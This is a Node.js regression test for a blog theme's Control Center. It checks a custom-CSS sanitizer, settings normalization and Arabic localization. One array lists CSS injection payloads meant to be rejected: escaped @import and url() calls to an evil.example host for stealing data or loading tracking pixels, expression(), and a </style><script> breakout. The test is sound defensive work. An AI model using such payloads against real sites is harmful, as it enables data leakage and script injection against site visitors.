#!/usr/bin/env node
'use strict';

const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');

const root = path.resolve(__dirname, '..');
const jsPath = path.join(root, 'deliverables/control-center/werlist-control-center.js');
const htmlPath = path.join(root, 'deliverables/control-center/werlist-control-center.html');
const themePath = path.join(root, 'deliverables/werlist99 personl.xml');
const controlJs = fs.readFileSync(jsPath, 'utf8');
const controlHtml = fs.readFileSync(htmlPath, 'utf8');
const theme = fs.readFileSync(themePath, 'utf8');

function between(source, start, end) {
  const begin = source.indexOf(start);
  assert.notEqual(begin, -1, `missing source marker: ${start}`);
  const finish = source.indexOf(end, begin + start.length);
  assert.notEqual(finish, -1, `missing end marker: ${end}`);
  return source.slice(begin, finish);
}

const sanitizerSource = between(
  controlJs,
  'function ccSanitizeCustomCss(value){',
  '\nfunction ccNormalizeSettings(source){',
);
const sanitize = new Function(`${sanitizerSource}\nreturn ccSanitizeCustomCss;`)();

const safeCss = '.article-callout{border-color:#2563eb}.article-callout > a:hover{color:rgb(10,20,30)}';
assert.equal(sanitize(safeCss), safeCss, 'safe local declarations remain usable');
assert.equal(sanitize(''), '', 'empty CSS remains a valid clear operation');
assert.equal(sanitize('x{color:red'.repeat(5_000)), null, 'oversized CSS is rejected');

const blockedCss = [
  '@import "https://evil.example/steal.css";',
  '@im\\70 ort "https://evil.example/steal.css";',
  'x{background:url(https://evil.example/pixel)}',
  'x{background:u\\72l(https://evil.example/pixel)}',
  'x{background:image-set(url(https://evil.example/pixel) 1x)}',
  'x{background-image:data:image/svg+xml,<svg/>}',
  'x{width:expression(alert(1))}',
  'x{behavior:url(https://evil.example/payload)}',
  'x{content:"</style><script>alert(1)</script>"}',
  'x{content:"]]>",color:red}',
  'x{/* hidden tokens */color:red}',
  'x{color:red',
  'x{color:red}}',
];
for (const payload of blockedCss) {
  assert.equal(sanitize(payload), null, `unsafe or malformed CSS must be rejected: ${payload}`);
}

const defaults = {
  version: 1, theme: 'dark', language: 'ar', primary: '#2563eb', accent: '#06b6d4',
  layoutWidth: 1180, radius: 22, fontSize: 100, motionReduced: false, lowData: false,
  customCss: '', logoUrl: '', brandName: 'werlist99', stickyHeader: true,
  announcementEnabled: false, announcementText: '', showSearch: true, showHeaderSocial: true,
  sections: {}, article: {}, sidebar: {}, ads: {}, advanced: {}, footer: {},
};
const normalizerSource = between(
  controlJs,
  'function ccNormalizeSettings(source){',
  '\nfunction ccLoadSettings(',
);
const normalize = new Function('source', `
  var CC_SETTINGS_DEFAULTS=${JSON.stringify(defaults)};
  function ccDefaultSettings(){return JSON.parse(JSON.stringify(CC_SETTINGS_DEFAULTS));}
  ${sanitizerSource}
  ${normalizerSource}
  return ccNormalizeSettings(source);
`);
assert.equal(normalize({ customCss: safeCss }).customCss, safeCss, 'normalization keeps approved CSS');
assert.equal(
  normalize({ customCss: 'x{background:u\\72l(https://evil.example/pixel)}' }).customCss,
  '',
  'escaped URL attempts cannot survive settings normalization',
);
assert.equal(
  normalize({ customCss: '@im\\70 ort "https://evil.example/steal.css";' }).customCss,
  '',
  'escaped at-rule attempts cannot survive settings normalization',
);

const localCssSource = between(
  controlJs,
  'function ccApplyLocalCss(value){',
  '\nfunction ccApplySettings(){',
);
const styleNodes = Object.create(null);
const notices = [];
const doc = {
  head: { appendChild(node) { styleNodes[node.id] = node; } },
  getElementById(id) { return styleNodes[id] || null; },
  createElement(tag) { return { tagName: tag, remove() { delete styleNodes[this.id]; } }; },
};
const applyLocalCss = new Function('document', 'ccSanitizeCustomCss', 'ccAnnounce', 'ccText',
  `${localCssSource}\nreturn ccApplyLocalCss;`)(doc, sanitize, (text) => notices.push(text), (key) => key);
assert.equal(applyLocalCss(safeCss), true);
assert.equal(styleNodes.werlistCCLocalCustomCSS.textContent, safeCss);
assert.equal(applyLocalCss('x{background:u\\72l(https://evil.example/pixel)}'), false);
assert.equal(styleNodes.werlistCCLocalCustomCSS.textContent, safeCss, 'rejected CSS never reaches the style sink');
assert.ok(notices.includes('custom_css_rejected'));

assert.match(controlJs, /data\.settings\.customCss!==undefined&&ccSanitizeCustomCss\(data\.settings\.customCss\)===null/);
assert.match(controlJs, /ccSanitizeCustomCss\(CC_SETTINGS\.customCss\)===null/);
assert.match(controlJs, /data-cc-i18n-aria/);
assert.match(controlJs, /data-cc-original-ar/);
for (const key of ['xml_upload_first', 'xml_not_loaded', 'native_sections', 'native_widgets']) {
  assert.match(controlJs, new RegExp(`${key}:'[^']+'`), `Arabic fallback override should cover ${key}`);
}
for (const match of controlHtml.matchAll(/<[^>]+aria-label='[^']+'[^>]*>/g)) {
  assert.match(match[0], /data-cc-i18n-aria=/, `static Control Center label lacks localization: ${match[0]}`);
}
assert.equal(theme.split(controlJs).length - 1, 1, 'installable XML embeds the audited Control Center JavaScript');
assert.equal(theme.split(controlHtml).length - 1, 1, 'installable XML embeds the synchronized Control Center markup');
const controlCss = fs.readFileSync(path.join(root, 'deliverables/control-center/werlist-control-center.css'), 'utf8');
assert.equal(theme.split(controlCss).length - 1, 1, 'installable XML embeds the synchronized Control Center styles');

console.log('Control Center sanitizer and localization regression checks passed.');
